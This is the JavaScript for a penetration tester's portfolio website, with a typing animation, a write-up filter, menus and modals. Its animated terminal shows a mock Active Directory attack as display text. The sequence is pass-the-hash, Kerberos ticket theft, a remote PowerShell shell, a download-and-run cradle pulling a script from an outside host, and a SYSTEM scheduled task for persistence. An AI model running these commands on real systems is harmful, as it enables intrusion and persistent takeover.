/* =========================================
   1. HERO TITLE TYPING EFFECT
   ========================================= */
const textElement = document.querySelector('.typing-effect');
const cursorElement = document.querySelector('.typing-cursor');
const heroSplit = document.querySelector('.hero-split');

if (textElement) {
    const phrases = [
        { text: "Red Team Operator.", color: "#c91616" },
        { text: "Penetration Tester.", color: "#00d2ff" },
        { text: "Security Researcher.", color: "#00e676" }
    ];

    let phraseIndex = 0;
    let charIndex = phrases[0].text.length;
    let isDeleting = true; // start after initial pause

    function applyPhraseColor(color) {
        if (heroSplit) {
            heroSplit.style.setProperty('--typing-color', color);
        }
        textElement.style.color = color;
        if (cursorElement) {
            cursorElement.style.color = color;
        }
    }

    // Initialize initial phrase color
    applyPhraseColor(phrases[0].color);

    function typeWriter() {
        const current = phrases[phraseIndex];
        const fullText = current.text;

        if (isDeleting) {
            if (cursorElement) cursorElement.classList.add('typing');
            textElement.textContent = fullText.substring(0, charIndex - 1);
            charIndex--;

            // Fast, crisp deleting cadence
            const delSpeed = 30 + Math.random() * 20;

            if (charIndex === 0) {
                isDeleting = false;
                phraseIndex = (phraseIndex + 1) % phrases.length;
                // Switch color on blank transition
                applyPhraseColor(phrases[phraseIndex].color);
                if (cursorElement) cursorElement.classList.remove('typing');
                setTimeout(typeWriter, 380); // Brief pause before starting next phrase
                return;
            }

            setTimeout(typeWriter, delSpeed);
        } else {
            if (cursorElement) cursorElement.classList.add('typing');
            textElement.textContent = fullText.substring(0, charIndex + 1);
            charIndex++;

            if (charIndex === fullText.length) {
                isDeleting = true;
                if (cursorElement) cursorElement.classList.remove('typing');
                setTimeout(typeWriter, 2200); // Hold completed phrase
                return;
            }

            // Natural human typing rhythm with subtle jitter and micro-pauses
            const lastChar = fullText[charIndex - 1];
            let typeDelay = 70 + Math.random() * 45;

            if (lastChar === ' ' || lastChar === '.') {
                typeDelay += 60;
            }

            setTimeout(typeWriter, typeDelay);
        }
    }

    setTimeout(typeWriter, 2000);
}


/* =========================================
   2. TERMINAL ATTACK SIMULATION (HOME - RESTORED COMPLEX)
   ========================================= */
const terminalOutput = document.getElementById('terminal-output');

if (terminalOutput) {
    const KALI = {
        CMD:     '#ff6b6b',    // Bright coral red – tool/command names
        TOOL:    '#e06c75',    // Softer red – subcommands
        ARG:     '#abb2bf',    // Cool grey – plain arguments
        FLAG:    '#61afef',    // Bright blue – flags/switches
        STR:     '#e5c07b',    // Amber/gold – string values & usernames
        PATH:    '#c678dd',    // Purple – paths, files
        IP:      '#56b6c2',    // Cyan – IP addresses, hostnames
        HASH:    '#d19a66',    // Warm orange – hashes, credentials
        DOMAIN:  '#98c379',    // Green – domain names
        OK:      '#98c379',    // Success green
        INFO:    '#61afef',    // Info blue
        WARN:    '#e5c07b',    // Warning amber
        ERR:     '#e06c75',    // Error red
        PWNED:   '#ff5555',    // Hard bright red – Pwn3d
        DIM:     '#5c6370',    // Comments / dimmed text
        WHITE:   '#dcdfe4',    // Near-white output text
        PS:      '#ff79c6',    // Pink – PowerShell prompt
        PS_CMD:  '#bd93f9',    // Purple – PS commands
        SYS:     '#ffb86c',    // Orange – SYSTEM / privilege tokens
    };

    const attackSequence = [
        // ── NXC SMB ─────────────────────────────────────────────────────────
        {
            type: 'command',
            prompt: '0x00knull@cypher : ~$ ',
            segments: [
                { text: 'nxc ',        color: KALI.CMD },
                { text: 'smb ',        color: KALI.TOOL },
                { text: '192.168.10.5 ', color: KALI.IP },
                { text: '-u ',         color: KALI.FLAG },
                { text: 'svc_deploy ', color: KALI.STR },
                { text: '-H ',         color: KALI.FLAG },
                { text: '8846F7EAEE8FB117AD06BDD830B7586C ', color: KALI.HASH },
                { text: '--local-auth', color: KALI.FLAG }
            ],
            delay: 50
        },
        { type: 'output-rich', delay: 100, parts: [
            { text: '[', color: KALI.DIM }, { text: '*', color: KALI.INFO }, { text: '] ', color: KALI.DIM },
            { text: '192.168.10.5 ', color: KALI.IP },
            { text: '(name:', color: KALI.DIM }, { text: 'DC01', color: KALI.STR }, { text: ') ', color: KALI.DIM },
            { text: '(domain:', color: KALI.DIM }, { text: 'corp.local', color: KALI.DOMAIN }, { text: ') ', color: KALI.DIM },
            { text: '(signing:', color: KALI.DIM }, { text: 'True', color: KALI.WARN }, { text: ')', color: KALI.DIM },
        ]},
        { type: 'output-rich', delay: 400, parts: [
            { text: '[', color: KALI.DIM }, { text: '+', color: KALI.OK }, { text: '] ', color: KALI.DIM },
            { text: 'corp.local', color: KALI.DOMAIN },
            { text: '\\svc_deploy ', color: KALI.STR },
            { text: '(', color: KALI.DIM }, { text: 'Pwn3d!', color: KALI.PWNED }, { text: ')', color: KALI.DIM },
        ]},

        // ── getTGT ──────────────────────────────────────────────────────────
        {
            type: 'command',
            prompt: '0x00knull@cypher : ~$ ',
            segments: [
                { text: 'impacket-getTGT ', color: KALI.CMD },
                { text: 'corp.local/', color: KALI.DOMAIN },
                { text: 'svc_deploy', color: KALI.STR },
                { text: ' -hashes ', color: KALI.FLAG },
                { text: ':', color: KALI.DIM },
                { text: '8846F7EAEE8FB117AD06BDD830B7586C', color: KALI.HASH }
            ],
            delay: 50
        },
        { type: 'output-rich', delay: 500, parts: [
            { text: '[', color: KALI.DIM }, { text: '*', color: KALI.INFO }, { text: '] ', color: KALI.DIM },
            { text: 'Saving ticket in ', color: KALI.WHITE },
            { text: 'svc_deploy.ccache', color: KALI.PATH },
        ]},

        // ── export KRB5 ─────────────────────────────────────────────────────
        {
            type: 'command',
            prompt: '0x00knull@cypher : ~$ ',
            segments: [
                { text: 'export ', color: KALI.CMD },
                { text: 'KRB5CCNAME', color: KALI.FLAG },
                { text: '=', color: KALI.DIM },
                { text: 'svc_deploy.ccache', color: KALI.PATH }
            ],
            delay: 30
        },
        { type: 'output', text: '', class: 'output-text', delay: 100 },

        // ── evil-winrm ──────────────────────────────────────────────────────
        {
            type: 'command',
            prompt: '0x00knull@cypher : ~$ ',
            segments: [
                { text: 'evil-winrm ', color: KALI.CMD },
                { text: '-i ', color: KALI.FLAG },
                { text: 'dc01.corp.local ', color: KALI.IP },
                { text: '-r ', color: KALI.FLAG },
                { text: 'corp.local', color: KALI.DOMAIN }
            ],
            delay: 50
        },
        { type: 'output-rich', delay: 800, parts: [
            { text: 'Info: ', color: KALI.INFO },
            { text: 'Establishing connection to remote endpoint...\n', color: KALI.WHITE },
            { text: '*Evil-WinRM*', color: KALI.PWNED },
            { text: ' PS ', color: KALI.PS },
            { text: 'C:\\Users\\svc_deploy\\Documents', color: KALI.PATH },
            { text: '> ', color: KALI.PS },
        ]},

        // ── IEX cradle ──────────────────────────────────────────────────────
        {
            type: 'command',
            prompt: '*Evil-WinRM* PS ...> ',
            promptColor: KALI.PS,
            segments: [
                { text: 'IEX ', color: KALI.PS_CMD },
                { text: '((', color: KALI.WHITE },
                { text: 'new-object ', color: KALI.CMD },
                { text: 'net.webclient', color: KALI.DOMAIN },
                { text: ').downloadstring(', color: KALI.WHITE },
                { text: "'http://10.10.99.5/c.ps1'", color: KALI.STR },
                { text: '))', color: KALI.WHITE }
            ],
            delay: 80
        },
        { type: 'output', text: '', class: 'output-text', delay: 600 },

        // ── whoami ──────────────────────────────────────────────────────────
        {
            type: 'command',
            prompt: '*Evil-WinRM* PS ...> ',
            promptColor: KALI.PS,
            segments: [
                { text: 'whoami', color: KALI.PS_CMD }
            ],
            delay: 40
        },
        { type: 'output-rich', delay: 200, parts: [
            { text: 'corp', color: KALI.DOMAIN },
            { text: '\\', color: KALI.DIM },
            { text: 'svc_deploy', color: KALI.STR },
        ]},

        // ── schtasks ─────────────────────────────────────────────────────────
        {
            type: 'command',
            prompt: '*Evil-WinRM* PS ...> ',
            promptColor: KALI.PS,
            segments: [
                { text: 'schtasks ', color: KALI.PS_CMD },
                { text: '/create ', color: KALI.FLAG },
                { text: '/sc ', color: KALI.FLAG },
                { text: 'onlogon ', color: KALI.STR },
                { text: '/tn ', color: KALI.FLAG },
                { text: '"Updater" ', color: KALI.STR },
                { text: '/tr ', color: KALI.FLAG },
                { text: '"C:\\Windows\\Temp\\u.exe" ', color: KALI.PATH },
                { text: '/ru ', color: KALI.FLAG },
                { text: 'SYSTEM', color: KALI.SYS }
            ],
            delay: 60
        },
        { type: 'output-rich', delay: 300, parts: [
            { text: 'SUCCESS: ', color: KALI.OK },
            { text: 'The scheduled task ', color: KALI.WHITE },
            { text: '"Updater"', color: KALI.STR },
            { text: ' has successfully been created.', color: KALI.WHITE },
        ]},
        { type: 'final-prompt', prompt: '*Evil-WinRM* PS ...> ', color: KALI.PS }
    ];

    let seqIndex = 0;
    // Track whether the user has manually scrolled up — if so, stop auto-scrolling
    let userScrolled = false;

    terminalOutput.addEventListener('scroll', () => {
        const distFromBottom = terminalOutput.scrollHeight - terminalOutput.scrollTop - terminalOutput.clientHeight;
        // If user scrolled more than 10px from bottom, they're reading — don't auto-scroll
        userScrolled = distFromBottom > 10;
    });

    function autoScroll() {
        if (!userScrolled) {
            terminalOutput.scrollTop = terminalOutput.scrollHeight;
        }
    }

    function runTerminal() {
        if (seqIndex >= attackSequence.length) return;

        const item = attackSequence[seqIndex];
        const line = document.createElement('div');
        line.style.marginBottom = "8px";
        line.style.fontFamily = "'JetBrains Mono', monospace";
        line.style.whiteSpace = "pre-wrap";
        terminalOutput.appendChild(line);

        if (item.type === 'command') {
            const promptSpan = document.createElement('span');
            promptSpan.className = 'prompt-user';
            promptSpan.textContent = item.prompt;
            if (item.promptColor) promptSpan.style.color = item.promptColor;
            else if (item.color) promptSpan.style.color = item.color;
            line.appendChild(promptSpan);

            const cmdWrapper = document.createElement('span');
            line.appendChild(cmdWrapper);

            const cursorSpan = document.createElement('span');
            cursorSpan.className = 'cursor-blink';
            cursorSpan.textContent = '█';
            line.appendChild(cursorSpan);

            let segmentIndex = 0;
            let charIndex = 0;

            function typeSegment() {
                if (segmentIndex < item.segments.length) {
                    const segment = item.segments[segmentIndex];
                    let currentSpan = cmdWrapper.children[segmentIndex];
                    if (!currentSpan) {
                        currentSpan = document.createElement('span');
                        currentSpan.style.color = segment.color;
                        cmdWrapper.appendChild(currentSpan);
                    }
                    if (charIndex < segment.text.length) {
                        currentSpan.textContent += segment.text.charAt(charIndex);
                        charIndex++;
                        autoScroll();
                        setTimeout(typeSegment, Math.random() * 30 + 30);
                    } else {
                        segmentIndex++;
                        charIndex = 0;
                        setTimeout(typeSegment, 20);
                    }
                } else {
                    line.removeChild(cursorSpan);
                    seqIndex++;
                    setTimeout(runTerminal, 500);
                }
            }
            typeSegment();

        } else if (item.type === 'output-rich') {
            item.parts.forEach(part => {
                const span = document.createElement('span');
                span.style.color = part.color;
                span.style.whiteSpace = 'pre-wrap';
                span.textContent = part.text;
                line.appendChild(span);
            });
            autoScroll();
            seqIndex++;
            setTimeout(runTerminal, item.delay);

        } else if (item.type === 'output') {
            if (item.text !== '') {
                line.className = item.class;
                line.textContent = item.text;
            }
            autoScroll();
            seqIndex++;
            setTimeout(runTerminal, item.delay);

        } else if (item.type === 'final-prompt') {
            const promptSpan = document.createElement('span');
            promptSpan.className = 'prompt-user';
            promptSpan.textContent = item.prompt;
            if (item.color) promptSpan.style.color = item.color;
            line.appendChild(promptSpan);
            const cursorSpan = document.createElement('span');
            cursorSpan.className = 'cursor-blink';
            cursorSpan.textContent = '█';
            line.appendChild(cursorSpan);
            autoScroll();
        }
    }
    setTimeout(runTerminal, 1000);
}









/* =========================================
   5. UNIFIED FILTER SYSTEM (HTB & THM)
   ========================================= */
const writeupGrid = document.getElementById('writeupGrid');

if (writeupGrid) {
    let collectDailyWriteups;
    let tagDefinitions = [];

    const isThmPage = writeupGrid.dataset.page === 'thm';
    let currentMode = 'machine';
    let archiveEntries = archiveDefaults;
    let options;
    let filters = { tags: [], os: [], diff: [] };

    // UI References
    const searchInput = document.getElementById('searchInput');
    const toggleBtns = document.querySelectorAll('.htb-modes [data-mode]');
    const ddTags = document.getElementById('dd-tags');
    const ddOS = document.getElementById('dd-os');
    const ddDiff = document.getElementById('dd-diff');
    const countDisplay = document.getElementById('count-display');
    const noResults = document.getElementById('noResults');

    function labelDirectorySearch(name) {
        const singular = /^(machines|challenges|rooms)$/i.test(name) && name.slice(0, -1).toLowerCase();
        const scope = singular ? singular + ' writeups' : name ? 'writeups in ' + name : 'this collection';
        searchInput.placeholder = 'Search ' + scope + '…';
        searchInput.setAttribute('aria-label', 'Search ' + scope);
        searchInput.closest('.room-toolbar').setAttribute('aria-label', 'Search and filter ' + scope);
    }

    function setRoomRecords(entries, configured) {
        options = renderRoomRecords(writeupGrid, entries);
        if (configured) for (const key of Object.keys(options)) {
            const seen = new Set();
            options[key] = [...configured[key], ...options[key]].filter(name=>{
                const normalized=name.toLowerCase();
                if (seen.has(normalized)) return false;
                seen.add(normalized); return true;
            });
        }
        document.getElementById('room-total').textContent = entries.length;
        for (const [group, values] of Object.entries(options)) {
            const keys = values.map(value => value.toLowerCase().replace(/\s+/g, '-'));
            filters[group] = filters[group].filter(value => keys.includes(value));
        }
        updateDropdownOptions();
        updateDropdownLabels();
        applyFilters();
    }

    // --- 2. INITIALIZATION ---

    function renderCollection() {
        const visibleEntries = isThmPage ? archiveEntries : archiveEntries.filter(item => (item.category || 'machine').toLowerCase() === currentMode);
        setRoomRecords(visibleEntries);
    }

    for (const button of toggleBtns) button.addEventListener('click', () => {
        currentMode = button.dataset.mode;
        for (const tab of toggleBtns) tab.setAttribute('aria-pressed', String(tab === button));
        document.getElementById('room-directory-title').textContent = button.textContent;
        labelDirectorySearch(button.textContent);
        ddOS.hidden = currentMode === 'challenge';
        filters = { tags: [], os: [], diff: [] };
        searchInput.value = '';
        document.getElementById('tag-search').value = '';
        renderCollection();
    });

    window.toggleDD = function (id) {
        document.querySelectorAll('.dropdown-content').forEach(el => {
            if (el.parentElement.id !== id) {
                el.classList.remove('show');
                el.parentElement.classList.remove('open');
                el.parentElement.querySelector('[aria-expanded]')?.setAttribute('aria-expanded', 'false');
            }
        });
        const parent = document.getElementById(id);
        const target = parent ? parent.querySelector('.dropdown-content') : null;
        if (target) {
            const isShown = target.classList.toggle('show');
            if (parent) parent.classList.toggle('open', isShown);
            parent.querySelector('[aria-expanded]')?.setAttribute('aria-expanded', String(isShown));
        }
    };

    window.filterList = function (inputId, listId) {
        const input = document.getElementById(inputId);
        const filter = input.value.toLowerCase();
        const list = document.getElementById(listId);
        const labels = list.getElementsByTagName('label');

        for (let i = 0; i < labels.length; i++) {
            const text = labels[i].innerText || labels[i].textContent;
            if (text.toLowerCase().indexOf(filter) > -1) {
                labels[i].style.display = "flex";
            } else {
                labels[i].style.display = "none";
            }
        }
    };

    window.onclick = function (e) {
        if (!e.target.closest('.custom-dropdown')) {
            document.querySelectorAll('.dropdown-content').forEach(el => el.classList.remove('show'));
            document.querySelectorAll('.custom-dropdown').forEach(el => el.classList.remove('open'));
            document.querySelectorAll('.room-filter[aria-expanded="true"]').forEach(btn => btn.setAttribute('aria-expanded', 'false'));
        }
    };


    // --- 3. HELPER FUNCTIONS ---

    function updateDropdownOptions() {
        const data = options;
        renderCheckboxList('list-tags', data.tags, 'tags');
        renderCheckboxList('list-os', data.os, 'os');
        renderCheckboxList('list-diff', data.diff, 'diff');


    }

    function renderCheckboxList(elementId, items, filterType) {
        const container = document.getElementById(elementId);
        if (!container) return;
        container.innerHTML = '';

        container.parentElement.onclick = function (e) { e.stopPropagation(); };

        const colorTags = filterType === 'tags';
        items.forEach(item => {
            const label = document.createElement('label');
            label.className = 'tag-option';

            const input = document.createElement('input');
            input.type = 'checkbox';
            input.value = item.toLowerCase().replace(/\s+/g, '-');
            input.checked = filters[filterType].includes(input.value);

            input.onchange = (e) => {
                const val = e.target.value;
                if (e.target.checked) {
                    filters[filterType].push(val);
                    label.classList.add('is-checked');
                } else {
                    filters[filterType] = filters[filterType].filter(x => x !== val);
                    label.classList.remove('is-checked');
                }
                updateDropdownLabels();
                applyFilters();
            };

            const textSpan = document.createElement('span');
            textSpan.className = 'tag-name';
            textSpan.textContent = item;
            if (colorTags) {
                label.classList.add('tags-row');
                textSpan.dataset.tag = item.toLowerCase().replace(/\s+/g, '');
                textSpan.textContent = '#' + item;
                ArchiveCatalog.tint(textSpan, ArchiveCatalog.definition(tagDefinitions, item)?.color);
            }

            label.appendChild(input);
            label.appendChild(textSpan);
            container.appendChild(label);
        });
        if (colorTags) window.applyDynamicTagStyles?.(container);
    }

    function updateDropdownLabels() {
        updateSingleLabel(ddTags, filters.tags, 'Tags');
        updateSingleLabel(ddOS, filters.os, 'OS');
        updateSingleLabel(ddDiff, filters.diff, 'Difficulty');
    }

    function updateSingleLabel(dropdown, array, title) {
        dropdown.querySelector('.dd-text').textContent = array.length ? title + ' (' + array.length + ')' : title;
        dropdown.classList.toggle('has-selection', array.length > 0);
    }

    // --- 4. FILTERING LOGIC ---

    function applyFilters() {
        const searchTerm = searchInput ? searchInput.value.trim().toLowerCase() : "";
        let visibleCount = 0;

        for (const card of writeupGrid.children) {
            const name = card.dataset.name.toLowerCase();
            const tags = card.dataset.tags.toLowerCase();
            const os = card.dataset.os.toLowerCase();
            const diff = card.dataset.diff.toLowerCase();

            const matchesSearch = name.includes(searchTerm);

            let matchesTags = true;
            if (filters.tags.length > 0) matchesTags = filters.tags.some(t => tags.split(',').includes(t));

            let matchesOS = true;
            if (filters.os.length > 0) matchesOS = filters.os.includes(os);

            let matchesDiff = true;
            if (filters.diff.length > 0) matchesDiff = filters.diff.includes(diff);

            if (matchesSearch && matchesTags && matchesOS && matchesDiff) {
                card.style.display = "";
                visibleCount++;
            } else {
                card.style.display = "none";
            }
        }

        if (countDisplay) countDisplay.textContent = visibleCount;
        noResults.hidden = visibleCount !== 0;
    }

    searchInput.addEventListener('input', applyFilters);
    renderCollection();

    {
        writeupGrid.closest('.archive-directory').addEventListener('keydown', event => {
            const menu = event.target.closest('.custom-dropdown.open');
            if (event.key === 'Escape' && menu) {
                toggleDD(menu.id);
                menu.querySelector('button').focus();
            }
        });
        document.getElementById('reset-room-filters').addEventListener('click', () => {
            filters = { tags: [], os: [], diff: [] };
            searchInput.value = '';
            document.getElementById('tag-search').value = '';
            updateDropdownOptions();
            updateDropdownLabels();
            applyFilters();
            searchInput.focus();
        });
    }

    // Auto-populate cards dynamically from writeups/manifest.json if available
    async function loadArchiveFromManifest() {
        try {
            const res = await fetch('writeups/manifest.json');
            if (!res.ok) return;
            const manifest = await res.json();
            if (!Array.isArray(manifest) || manifest.length === 0) return;

            const isThm = writeupGrid.dataset.page === 'thm';
            const pagePlatform = isThm ? 'thm' : 'htb';
            const records = manifest.filter(item => item.status !== 'Hidden' && (item.platform || '').toLowerCase() === pagePlatform);
            const published = collectDailyWriteups ? collectDailyWriteups(records) : records;
            archiveEntries = archiveWithWriteups(archiveDefaults, published);
            renderCollection();
        } catch (err) {
            // Keep fallback static cards on error
        }
    }

    showCatalogArchive(writeupGrid, (entries, category, edition, platform, section) => {
        labelDirectorySearch(section?.name || edition?.name || category?.name);
        filters = { tags: [], os: [], diff: [] };
        searchInput.value = '';
        document.getElementById('tag-search').value = '';
        ddOS.hidden = platform === 'htb' && category?.id === 'challenge';
        tagDefinitions = [...(edition?.tags || []), ...(category?.tags || [])];
        setRoomRecords(entries, {tags:tagDefinitions.map(t=>t.name), os:['Windows','Linux','Network','Other'],
            diff:edition?.difficulties?.length ? edition.difficulties : category?.difficulties || []});
    }).catch(() => {
        collectDailyWriteups = isThmPage ? initAdventArchive() : null;
        loadArchiveFromManifest();
    });
}





/* =========================================
   8. MOBILE MENU TOGGLE (GLOBAL)
   ========================================= */
const menu = document.querySelector('#mobile-menu');
const nav = document.querySelector('.nav-links');
if (menu) {
    menu.addEventListener('click', () => {
        nav.classList.toggle('active');
    });
}

// Keep search shortcuts available on older compiled articles and subpaths.
if (nav && document.currentScript) {
    const search = document.createElement('script');
    search.src = new URL('writeup-search.js', document.currentScript.src);
    document.head.append(search);
}

const contactSection = document.getElementById('contact');
const homeLink = nav?.querySelector('a[href="#"]');
const contactLink = nav?.querySelector('a[href="#contact"]');
if (contactSection && homeLink && contactLink) {
    const observer = new IntersectionObserver(([entry]) => {
        const atContact = entry.isIntersecting;
        homeLink.classList.toggle('active', !atContact);
        contactLink.classList.toggle('active', atContact);
        if (atContact) {
            homeLink.removeAttribute('aria-current');
            contactLink.setAttribute('aria-current', 'location');
        } else {
            contactLink.removeAttribute('aria-current');
            homeLink.setAttribute('aria-current', 'page');
        }
    });
    observer.observe(contactSection);
}


/* =========================================
   10. CLIPBOARD COPY FUNCTION (Text Swap)
   ========================================= */
function copyToClipboard(text, element) {
    function applyFeedback() {
        // 1. Save Original State
        const originalText = element.innerText;
        const originalBorder = element.style.borderColor;
        const originalColor = element.style.color;

        // 2. Apply "Hacker" Feedback
        element.innerText = ">> COPIED! <<";
        element.style.borderColor = "#9fef00";
        element.style.color = "#9fef00";
        element.style.boxShadow = "0 0 15px rgba(159, 239, 0, 0.2)";

        // 3. Revert after exactly 1.5 seconds
        setTimeout(() => {
            element.innerText = originalText;
            element.style.borderColor = originalBorder;
            element.style.color = originalColor;
            element.style.boxShadow = "";
        }, 1500);
    }

    // Try modern clipboard API first
    if (navigator.clipboard && window.isSecureContext) {
        navigator.clipboard.writeText(text).then(applyFeedback).catch(err => {
            console.error('Clipboard API failed:', err);
            // Fallback for secure context failures
            fallbackCopy(text);
            applyFeedback();
        });
    } else {
        // Fallback for file:// protocol or non-secure contexts
        fallbackCopy(text);
        applyFeedback();
    }
}

function fallbackCopy(text) {
    const textarea = document.createElement('textarea');
    textarea.value = text;
    textarea.style.position = 'fixed';
    textarea.style.left = '-9999px';
    textarea.style.top = '-9999px';
    document.body.appendChild(textarea);
    textarea.focus();
    textarea.select();
    try {
        document.execCommand('copy');
    } catch (err) {
        console.error('Fallback copy failed:', err);
    }
    document.body.removeChild(textarea);
}


/* =========================================
   CERTIFICATE MODAL
   ========================================= */
(function () {
    const dialog = document.getElementById('certModal');
    if (!dialog) return;

    const image = dialog.querySelector('.credential-image');
    let opener;
    let previousOverflow;

    document.querySelectorAll('.cert-view-btn').forEach(button => {
        button.addEventListener('click', () => {
            opener = button;
            image.alt = button.dataset.cert + ' certificate';
            image.src = button.dataset.img;
            previousOverflow = document.body.style.overflow;
            document.body.style.overflow = 'hidden';
            dialog.showModal();
        });
    });

    dialog.querySelector('.credential-close').addEventListener('click', () => dialog.close());
    dialog.addEventListener('click', event => {
        if (event.target !== dialog) return;
        const rect = dialog.getBoundingClientRect();
        if (event.clientX < rect.left || event.clientX > rect.right ||
            event.clientY < rect.top || event.clientY > rect.bottom) dialog.close();
    });
    dialog.addEventListener('close', () => {
        document.body.style.overflow = previousOverflow;
        opener?.focus({ preventScroll: true });
    });
})();

/* =========================================
   SCROLL REVEAL — .reveal elements
   ========================================= */
(function () {
    const revealEls = document.querySelectorAll('.reveal');
    if (!revealEls.length) return;

    const io = new IntersectionObserver((entries) => {
        entries.forEach(entry => {
            if (entry.isIntersecting) {
                entry.target.classList.add('in-view');
                io.unobserve(entry.target);
            }
        });
    }, {
        threshold: 0.1,
        rootMargin: '0px 0px -40px 0px'
    });

    revealEls.forEach(el => io.observe(el));
})();


/* Display one tool description while its link is hovered or keyboard-focused. */
(() => {
    const list = document.querySelector('.tool-list');
    if (!list) return;
    const box = list.closest('.tool-arsenal-box');
    const description = box.querySelector('.tool-description');
    box.addEventListener('pointermove', event => {
        if (event.pointerType === 'touch') return;
        const bounds = box.getBoundingClientRect();
        box.style.setProperty('--box-mouse-x', (event.clientX - bounds.left) + 'px');
        box.style.setProperty('--box-mouse-y', (event.clientY - bounds.top) + 'px');
    });
    box.addEventListener('pointerleave', () => {
        box.style.removeProperty('--box-mouse-x');
        box.style.removeProperty('--box-mouse-y');
    });
    const idle = description.firstElementChild;
    let visible = idle;
    function preview(message) {
        visible.classList.remove('is-visible');
        message.classList.add('is-visible');
        visible = message;
    }
    for (const link of list.querySelectorAll('a')) {
        // Overlapping messages reserve enough space for the longest one at any viewport width.
        const message = document.createElement('span');
        message.textContent = link.getAttribute('aria-description');
        description.append(message);
        link.parentElement.addEventListener('pointerenter', event => {
            if (event.pointerType !== 'touch') preview(message);
        });
        link.parentElement.addEventListener('pointerleave', () => preview(idle));
        link.addEventListener('focus', () => {
            if (link.matches(':focus-visible')) preview(message);
        });
        link.addEventListener('blur', () => preview(idle));
    }
    document.addEventListener('keydown', event => {
        if (event.key === 'Escape' && visible !== idle) preview(idle);
    });
})();

/* =========================================
   WRITEUP TAG COLORS (DARK CYBER TINT)
   Automatically maps writeup tags to distinct cyber colors
   ========================================= */
(function initTagStyles() {
    function applyTags(root = document) {
        root.querySelectorAll('.tags-row span').forEach(el => {
            const raw = el.textContent.trim();
            const clean = raw.replace(/^[#\s]+|[#\s]+$/g, '').toLowerCase();
            el.classList.add('tag-' + clean.replace(/\s+/g, ''));
            el.setAttribute('data-tag', clean);
            
            // Check if styled by stylesheet; if unstyled custom tag, apply fallback tint
            const computedColor = window.getComputedStyle(el).color;
            if ((computedColor === 'rgb(226, 232, 240)' || !computedColor) && typeof ArchiveCatalog !== 'undefined') {
                const color = ArchiveCatalog.fallbackTagColor(clean);
                el.style.color = color;
                el.style.backgroundColor = color + '1f'; // ~12% alpha in hex
                el.style.borderColor = color + '59';     // ~35% alpha in hex
            }
        });
    }

    window.applyDynamicTagStyles = applyTags;

    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', () => applyTags());
    } else {
        applyTags();
    }
})();

/* =========================================
   AUTO-POPULATE RECENT WRITE-UPS (HOMEPAGE)
   Takes top 3 newest writeups from manifest.json
   ========================================= */
async function loadRecentWriteups() {
    const grid = document.getElementById('recent-writeups');
    if (!grid) return;
    const status = document.getElementById('recent-status');
    try {
        const response = await fetch('writeups/manifest.json', { cache: 'no-cache' });
        if (!response.ok) throw new Error('Manifest unavailable');
        const manifest = await response.json();
        const recent = manifest.filter(item => item.slug && item.url && item.status !== 'Hidden')
            .sort((a, b) => (b.publishedAt ?? b.timestamp ?? 0) - (a.publishedAt ?? a.timestamp ?? 0)).slice(0, 3);
        const catalog = await ArchiveCatalog.ready.catch(() => null);
        renderRoomRecords(grid, catalog ? recent.map(item => ArchiveCatalog.decorate(catalog, item)) : recent, catalog?.recentBadges);
        status.hidden = recent.length > 0;
        if (!recent.length) status.textContent = 'No writeups published yet.';
    } catch {
        status.hidden = false;
        status.textContent = 'Recent writeups could not be loaded.';
    }
}

if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', loadRecentWriteups);
} else {
    loadRecentWriteups();
}
